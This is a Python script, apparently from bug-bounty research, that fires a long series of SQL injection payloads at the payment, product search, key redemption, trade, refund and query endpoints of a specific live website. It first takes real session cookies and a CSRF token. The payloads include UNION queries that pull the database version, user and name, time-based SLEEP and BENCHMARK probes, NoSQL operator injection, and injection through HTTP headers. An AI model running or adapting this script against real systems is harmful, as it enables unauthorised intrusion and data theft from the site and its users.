#!/usr/bin/env python3
"""
Aigun Deep Injection Probe
Focus: pay endpoint (showed diff behavior), blind boolean, session-aware, header injection
"""
import requests, json, time, os, urllib3, re
urllib3.disable_warnings()

OUTPUT_DIR = os.path.join(os.path.dirname(__file__), "aigun-inject-results")
os.makedirs(OUTPUT_DIR, exist_ok=True)

# ── Session setup: grab real cookies/CSRF from browsing ─────────────────
def get_session():
    s = requests.Session()
    s.headers.update({
        "X-Intigriti-Research": "Shadowdown",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
        "Accept": "application/json, text/html, */*",
        "Accept-Language": "en-US,en;q=0.9",
        "Referer": "https://aigun.online/item/5",
        "Origin": "https://aigun.online",
    })
    s.verify = False
    
    # Step 1: Visit main page to get session cookies
    print("[*] Grabbing session from aigun.online/item/5...")
    r = s.get("https://aigun.online/item/5", timeout=15)
    print(f"    Page: {r.status_code} | Cookies: {dict(s.cookies)}")
    
    # Extract any CSRF token from page
    csrf = None
    token_match = re.search(r'name="[_]?token".*?value="([^"]+)"', r.text)
    if token_match:
        csrf = token_match.group(1)
        print(f"    CSRF token found: {csrf}")
    
    meta_match = re.search(r'meta.*?csrf.*?content="([^"]+)"', r.text, re.I)
    if meta_match:
        csrf = meta_match.group(1)
        print(f"    CSRF meta found: {csrf}")
    
    # Also grab key.aigun.online session
    print("[*] Grabbing session from key.aigun.online...")
    r2 = s.get("https://key.aigun.online/", timeout=15)
    print(f"    Key page: {r2.status_code} | Cookies: {dict(s.cookies)}")
    
    return s, csrf

s, csrf = get_session()

results = []
def probe(name, url, method="POST", body=None, params=None, extra_headers=None):
    """Fire a probe and log results."""
    hdrs = {}
    if extra_headers:
        hdrs.update(extra_headers)
    if csrf:
        hdrs["X-CSRF-Token"] = csrf
    
    t0 = time.time()
    try:
        if method == "POST":
            r = s.post(url, json=body, params=params, headers=hdrs, timeout=12)
        else:
            r = s.get(url, params=params, headers=hdrs, timeout=12)
        elapsed = time.time() - t0
        
        result = {
            "name": name, "url": url, "status": r.status_code,
            "time_ms": round(elapsed * 1000), "len": len(r.text),
            "body": r.text[:1000], "cookies": dict(s.cookies),
        }
        results.append(result)
        
        marker = "  "
        if result["len"] != 42 and result["len"] != 96 and result["len"] != 26:
            marker = ">>"
        
        print(f"  [{r.status_code}] {elapsed*1000:>6.0f}ms {len(r.text):>5}b {marker} {name}")
        if len(r.text) < 500:
            print(f"       {r.text[:300]}")
        else:
            print(f"       {r.text[:200]}...")
        return result
    except Exception as e:
        elapsed = time.time() - t0
        print(f"  [ERR] {elapsed*1000:>6.0f}ms       {name}: {e}")
        return None

# ═══════════════════════════════════════════════════════════════════════
# PHASE 1: PAY ENDPOINT - BLIND BOOLEAN & NUMERIC INJECTION
# The only endpoint that showed differential behavior
# itemId is likely INTEGER — no quotes needed for numeric injection
# ═══════════════════════════════════════════════════════════════════════
print("\n" + "="*70)
print("PHASE 1: /user/api/index/pay — Blind Boolean & Numeric Injection")
print("="*70)

pay_url = "https://aigun.online/user/api/index/pay"

# Baseline with session cookies
probe("pay BASELINE itemId=5", pay_url, params={"itemId": "5"})
probe("pay BASELINE itemId=3", pay_url, params={"itemId": "3"})
probe("pay BASELINE itemId=1", pay_url, params={"itemId": "1"})
probe("pay BASELINE itemId=0", pay_url, params={"itemId": "0"})
probe("pay BASELINE itemId=999", pay_url, params={"itemId": "999"})
probe("pay BASELINE itemId=-1", pay_url, params={"itemId": "-1"})

# Numeric blind boolean (no quotes — integer context)
probe("pay BOOL TRUE 5 AND 1=1", pay_url, params={"itemId": "5 AND 1=1"})
probe("pay BOOL FALSE 5 AND 1=2", pay_url, params={"itemId": "5 AND 1=2"})
probe("pay BOOL TRUE 5 AND 2>1", pay_url, params={"itemId": "5 AND 2>1"})
probe("pay BOOL FALSE 5 AND 1>2", pay_url, params={"itemId": "5 AND 1>2"})

# Math expressions — if interpreted, 6-1=5 should return same as 5
probe("pay MATH 6-1", pay_url, params={"itemId": "6-1"})
probe("pay MATH 4+1", pay_url, params={"itemId": "4+1"})
probe("pay MATH 10/2", pay_url, params={"itemId": "10/2"})
probe("pay MATH 5*1", pay_url, params={"itemId": "5*1"})

# Conditional (MySQL IF, CASE)
probe("pay IF TRUE", pay_url, params={"itemId": "IF(1=1,5,0)"})
probe("pay IF FALSE", pay_url, params={"itemId": "IF(1=2,5,0)"})
probe("pay CASE TRUE", pay_url, params={"itemId": "CASE WHEN 1=1 THEN 5 ELSE 0 END"})
probe("pay CASE FALSE", pay_url, params={"itemId": "CASE WHEN 1=2 THEN 5 ELSE 0 END"})

# Stacked / UNION (numeric context)
probe("pay UNION 1", pay_url, params={"itemId": "5 UNION SELECT 1"})
probe("pay UNION 2", pay_url, params={"itemId": "5 UNION SELECT 1,2"})
probe("pay UNION 3", pay_url, params={"itemId": "5 UNION SELECT 1,2,3"})
probe("pay UNION 4", pay_url, params={"itemId": "5 UNION SELECT 1,2,3,4"})
probe("pay UNION 5", pay_url, params={"itemId": "5 UNION SELECT 1,2,3,4,5"})
probe("pay UNION ver", pay_url, params={"itemId": "0 UNION SELECT @@version"})
probe("pay UNION ver2", pay_url, params={"itemId": "0 UNION SELECT @@version,2"})
probe("pay UNION ver3", pay_url, params={"itemId": "0 UNION SELECT @@version,2,3"})
probe("pay UNION user", pay_url, params={"itemId": "0 UNION SELECT user(),2"})
probe("pay UNION db", pay_url, params={"itemId": "0 UNION SELECT database(),2"})

# Time-based (numeric context)
probe("pay SLEEP 0", pay_url, params={"itemId": "5 AND SLEEP(0)"})
probe("pay SLEEP 3", pay_url, params={"itemId": "5 AND SLEEP(3)"})
probe("pay SLEEP 5", pay_url, params={"itemId": "5 AND SLEEP(5)"})
probe("pay BENCHMARK", pay_url, params={"itemId": "5 AND BENCHMARK(5000000,SHA1('x'))"})

# POST body instead of query string
probe("pay POST body", pay_url, body={"itemId": 5})
probe("pay POST body sqli", pay_url, body={"itemId": "5 AND 1=1"})
probe("pay POST body nosql", pay_url, body={"itemId": {"$ne": None}})
probe("pay POST body union", pay_url, body={"itemId": "0 UNION SELECT @@version,2,3"})

# ═══════════════════════════════════════════════════════════════════════
# PHASE 2: COMMODITY ENDPOINT — KEYWORDS DEEP INJECTION
# Returns real data (product listings), potential for data extraction
# ═══════════════════════════════════════════════════════════════════════
print("\n" + "="*70)
print("PHASE 2: /user/api/index/commodity — Keywords Deep Injection")
print("="*70)

comm_url = "https://aigun.online/user/api/index/commodity"

# Baselines
probe("comm BASELINE", comm_url, body={"keywords": "", "limit": 10, "page": 1})
probe("comm BASELINE chat", comm_url, body={"keywords": "ChatGPT", "limit": 10, "page": 1})
probe("comm BASELINE limit999", comm_url, body={"keywords": "", "limit": 999, "page": 1})

# LIKE injection (if keywords is used in LIKE clause)
probe("comm LIKE %", comm_url, body={"keywords": "%", "limit": 100, "page": 1})
probe("comm LIKE _", comm_url, body={"keywords": "_", "limit": 100, "page": 1})
probe("comm LIKE %%", comm_url, body={"keywords": "%%", "limit": 100, "page": 1})

# Boolean blind via keywords
probe("comm BOOL TRUE", comm_url, body={"keywords": "' OR '1'='1", "limit": 100, "page": 1})
probe("comm BOOL FALSE", comm_url, body={"keywords": "' OR '1'='2", "limit": 100, "page": 1})
probe("comm BOOL TRUE2", comm_url, body={"keywords": "' OR 1=1--", "limit": 100, "page": 1})
probe("comm BOOL FALSE2", comm_url, body={"keywords": "' OR 1=2--", "limit": 100, "page": 1})

# UNION via keywords
for cols in range(1, 12):
    sel = ",".join([str(i) for i in range(1, cols+1)])
    probe(f"comm UNION {cols}col", comm_url, body={"keywords": f"' UNION SELECT {sel}--", "limit": 100, "page": 1})

# Version extraction attempts
probe("comm UNION ver", comm_url, body={"keywords": "' UNION SELECT @@version--", "limit": 100, "page": 1})
probe("comm UNION user", comm_url, body={"keywords": "' UNION SELECT user()--", "limit": 100, "page": 1})

# Inject via limit/page (integer params)
probe("comm limit sqli", comm_url, body={"keywords": "test", "limit": "10 AND 1=1", "page": 1})
probe("comm limit union", comm_url, body={"keywords": "test", "limit": "10 UNION SELECT 1", "page": 1})
probe("comm page sqli", comm_url, body={"keywords": "test", "limit": 10, "page": "1 AND 1=1"})
probe("comm page union", comm_url, body={"keywords": "test", "limit": 10, "page": "1 UNION SELECT 1"})
probe("comm categoryId sqli", comm_url, body={"keywords": "", "limit": 10, "page": 1, "categoryId": "3 AND 1=1"})
probe("comm categoryId union", comm_url, body={"keywords": "", "limit": 10, "page": 1, "categoryId": "0 UNION SELECT 1,2,3"})

# ═══════════════════════════════════════════════════════════════════════
# PHASE 3: CDK ENDPOINTS WITH SESSION — MAYBE CSRF WAS THE ISSUE
# ═══════════════════════════════════════════════════════════════════════
print("\n" + "="*70)
print("PHASE 3: key.aigun.online — Session-Aware CDK Probing")
print("="*70)

# Now with cookies from the main page
probe("key_redeem SESSION clean", "https://key.aigun.online/api/redeem", body={"code": "AAAA1111BBBB2222"})
probe("key_redeem SESSION sqli", "https://key.aigun.online/api/redeem", body={"code": "' OR '1'='1"})

# Try 16-char payloads that pass format validation
# 16 chars exactly with SQL inside
probe("key_redeem 16char OR", "https://key.aigun.online/api/redeem", body={"code": "' OR '1'='1'  --"})  # 16 chars
probe("key_redeem 16char UNION", "https://key.aigun.online/api/redeem", body={"code": "'UNION SELECT 1-"})  # 16 chars
probe("key_redeem 16char NULL", "https://key.aigun.online/api/redeem", body={"code": "NULL'OR'1'='1'--"})  # 16 chars
probe("key_redeem 16char tick", "https://key.aigun.online/api/redeem", body={"code": "AAAA'BBBCCCDDDD"})  # 16 chars with single quote

# Try hex/encoded
probe("key_redeem hex", "https://key.aigun.online/api/redeem", body={"code": "0x27204f5220312d"})
probe("key_redeem url encode", "https://key.aigun.online/api/redeem", body={"code": "%27%20OR%201=1--"})

# ═══════════════════════════════════════════════════════════════════════
# PHASE 4: HEADER INJECTION
# Try injecting via HTTP headers that might be logged/queried
# ═══════════════════════════════════════════════════════════════════════
print("\n" + "="*70)
print("PHASE 4: Header Injection Across All Endpoints")
print("="*70)

header_payloads = {
    "X-Forwarded-For": "' OR 1=1--",
    "X-Real-IP": "' OR 1=1--",
    "Referer": "https://aigun.online/' OR 1=1--",
    "Cookie": "session=' OR 1=1--",
    "X-Forwarded-Host": "' OR 1=1--",
    "X-Custom-Header": "' UNION SELECT @@version--",
    "Accept-Language": "en' OR 1=1--",
    "True-Client-IP": "' OR 1=1--",
}

for hdr_name, hdr_val in header_payloads.items():
    probe(f"header {hdr_name}", pay_url, params={"itemId": "5"}, extra_headers={hdr_name: hdr_val})
    probe(f"header {hdr_name} key", "https://key.aigun.online/api/redeem", body={"code": "AAAA1111BBBB2222"}, extra_headers={hdr_name: hdr_val})

# ═══════════════════════════════════════════════════════════════════════
# PHASE 5: VALUATION / TRADE — DIFFERENT BODY SHAPES
# ═══════════════════════════════════════════════════════════════════════
print("\n" + "="*70)
print("PHASE 5: Valuation & Trade Body Shape Testing")
print("="*70)

val_url = "https://aigun.online/user/api/index/valuation"
# Try different body shapes — maybe needs specific form fields
probe("val form-data", val_url, body={"item_id": 5, "quantity": 1, "sku": "test"})
probe("val item_id int", val_url, body={"item_id": "5 AND 1=1"})
probe("val id field", val_url, body={"id": 5})
probe("val id sqli", val_url, body={"id": "5 AND SLEEP(3)"})
probe("val num field", val_url, body={"num": 1, "item_id": 5})
probe("val productId", val_url, body={"productId": 5})
probe("val product_id", val_url, body={"product_id": "5 UNION SELECT 1"})

# Trade with various field combos
trade_url = "https://aigun.online/user/api/order/trade"
probe("trade baseline", trade_url, body={"itemId": 5, "pay_id": 2, "quantity": 1})
probe("trade pay_id sqli", trade_url, body={"itemId": 5, "pay_id": "2 AND 1=1", "quantity": 1})
probe("trade pay_id union", trade_url, body={"itemId": 5, "pay_id": "0 UNION SELECT @@version", "quantity": 1})
probe("trade quantity sqli", trade_url, body={"itemId": 5, "pay_id": 2, "quantity": "1 AND 1=1"})

# Refund with tradeNo
refund_url = "https://aigun.online/user/api/index/requestRefund"
probe("refund baseline", refund_url, body={"tradeNo": "TEST123456"})
probe("refund sqli", refund_url, body={"tradeNo": "' OR 1=1--"})
probe("refund union", refund_url, body={"tradeNo": "' UNION SELECT @@version,2,3--"})
probe("refund nosql", refund_url, body={"tradeNo": {"$ne": None}})
probe("refund sleep", refund_url, body={"tradeNo": "' AND SLEEP(5)--"})

# ═══════════════════════════════════════════════════════════════════════
# PHASE 6: QUERY ENDPOINT — tradeNo INJECTION
# ═══════════════════════════════════════════════════════════════════════
print("\n" + "="*70)
print("PHASE 6: Query Endpoint tradeNo Injection")
print("="*70)

query_url = "https://aigun.online/user/api/index/query"
probe("query baseline", query_url, body={"keywords": "", "page": 1, "limit": 10})
probe("query tradeNo", query_url, body={"tradeNo": "' OR 1=1--", "page": 1, "limit": 10})
probe("query tradeNo union", query_url, body={"tradeNo": "' UNION SELECT 1,2,3--", "page": 1, "limit": 10})
probe("query GET tradeNo", "https://aigun.online/user/index/query", method="GET", params={"tradeNo": "' OR 1=1--"})
probe("query GET tradeNo union", "https://aigun.online/user/index/query", method="GET", params={"tradeNo": "' UNION SELECT @@version--"})

# ═══════════════════════════════════════════════════════════════════════
# SAVE & ANALYZE
# ═══════════════════════════════════════════════════════════════════════
print("\n" + "="*70)
print("ANALYSIS")
print("="*70)

# Save all
ts = time.strftime("%Y%m%d_%H%M%S")
with open(os.path.join(OUTPUT_DIR, f"deep_probe_{ts}.json"), "w", encoding="utf-8") as f:
    json.dump(results, f, indent=2, ensure_ascii=False)

# Find differentials — responses that differ from baseline for same endpoint prefix
print("\nDIFFERENTIAL ANALYSIS:")
endpoints = {}
for r in results:
    prefix = r["name"].split()[0] + " " + r["name"].split()[1] if len(r["name"].split()) > 1 else r["name"]
    ep = r["url"]
    if ep not in endpoints:
        endpoints[ep] = []
    endpoints[ep].append(r)

for ep, probes in endpoints.items():
    sizes = set(p["len"] for p in probes)
    statuses = set(p["status"] for p in probes)
    if len(sizes) > 1 or len(statuses) > 1:
        print(f"\n  [!] DIFFERENTIAL on {ep}")
        print(f"      Unique sizes: {sorted(sizes)}")
        print(f"      Unique statuses: {sorted(statuses)}")
        for p in probes:
            marker = " **" if p["len"] != probes[0]["len"] or p["status"] != probes[0]["status"] else ""
            print(f"        [{p['status']}] {p['len']:>5}b {p['time_ms']:>5}ms  {p['name']}{marker}")

# Time anomalies
print("\nTIME ANOMALIES (>3000ms):")
for r in results:
    if r["time_ms"] > 3000:
        print(f"  [!] {r['time_ms']}ms  {r['name']} => {r['body'][:200]}")

print(f"\nTotal probes: {len(results)}")
print(f"Results saved to aigun-inject-results/deep_probe_{ts}.json")
